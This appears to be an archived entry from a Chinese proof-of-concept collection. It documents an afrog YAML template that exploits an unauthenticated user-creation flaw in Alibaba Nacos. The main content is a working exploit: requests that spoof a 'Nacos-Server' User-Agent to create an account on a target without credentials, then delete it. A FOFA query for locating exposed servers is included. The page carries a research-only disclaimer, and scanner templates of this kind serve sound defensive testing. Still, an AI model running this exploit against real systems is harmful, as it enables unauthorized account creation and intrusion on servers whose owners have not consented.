---
title: 'nacos-create-user-unauthorized: Nacos Unauthorized Create User'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/nacos-create-user-unauthorized.yaml
biupoc_url: https://poc.biu.life/ti/G-Io8DM3icWvgApC2M50Nw1FiUaSCIPlV4wNfIVupvy0n0fxXigbWF6MajB36HwgZli4seErzTouppLqGgtHNDpCNJtRy3g
references:
- https://github.com/Al1ex/Alibab-Nacos-Unauthorized-Login
- https://github.com/projectdiscovery/nuclei-templates/issues/12508
- https://www.sentinelone.com/vulnerability-database/cve-2021-29441/
- https://s4e.io/tools/nacos-unauthenticated-access-scanner
- https://github.com/alibaba/nacos/issues/9732
- https://jiwo.org/ken/detail.php?id=3060
- https://medium.com/@Parag_Bagul/how-i-was-able-to-bypass-philips-authentication-c3bd3e1df9ff
- https://www.sentinelone.com/vulnerability-database/cve-2021-29442/
- https://github.com/alibaba/nacos/issues/12170
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
---

# nacos-create-user-unauthorized: Nacos Unauthorized Create User

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G-Io8DM3icWvgApC2M50Nw1FiUaSCIPlV4wNfIVupvy0n0fxXigbWF6MajB36HwgZli4seErzTouppLqGgtHNDpCNJtRy3g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa app="NACOS"

## PoC

```yaml
id: nacos-create-user-unauthorized

info:
  name: Nacos Unauthorized Create User
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa app="NACOS"
  tags: nacos,unauth
  created: 2023/07/07

set:
  r1: randomLowercase(8)
  r2: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /nacos/v1/auth/users?username={{r1}}&password={{r2}}
      headers:
        User-Agent: Nacos-Server
    expression: response.status == 200 && response.body.bcontains(bytes("create user ok!"))
  r1:
    request:
      method: POST
      path: /v1/auth/users?username={{r1}}&password={{r2}}
      headers:
        User-Agent: Nacos-Server
    expression: response.status == 200 && response.body.bcontains(bytes("create user ok!"))
  r2:
    request:
      method: DELETE
      path: /nacos/v1/auth/users?username={{r1}}
      headers:
        User-Agent: Nacos-Server
    expression: true
expression: (r0() && r2()) || (r1() && r2())
```

独立文件：[`pocs/2025/2025_nacos-create-user-unauthorized-nacos-unauthorized-create-user.yaml`](../../pocs/2025/2025_nacos-create-user-unauthorized-nacos-unauthorized-create-user.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/nacos-create-user-unauthorized.yaml
- https://github.com/Al1ex/Alibab-Nacos-Unauthorized-Login
- https://github.com/projectdiscovery/nuclei-templates/issues/12508
- https://www.sentinelone.com/vulnerability-database/cve-2021-29441/
- https://s4e.io/tools/nacos-unauthenticated-access-scanner
- https://github.com/alibaba/nacos/issues/9732
- https://jiwo.org/ken/detail.php?id=3060
- https://medium.com/@Parag_Bagul/how-i-was-able-to-bypass-philips-authentication-c3bd3e1df9ff
- https://www.sentinelone.com/vulnerability-database/cve-2021-29442/
- https://github.com/alibaba/nacos/issues/12170
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
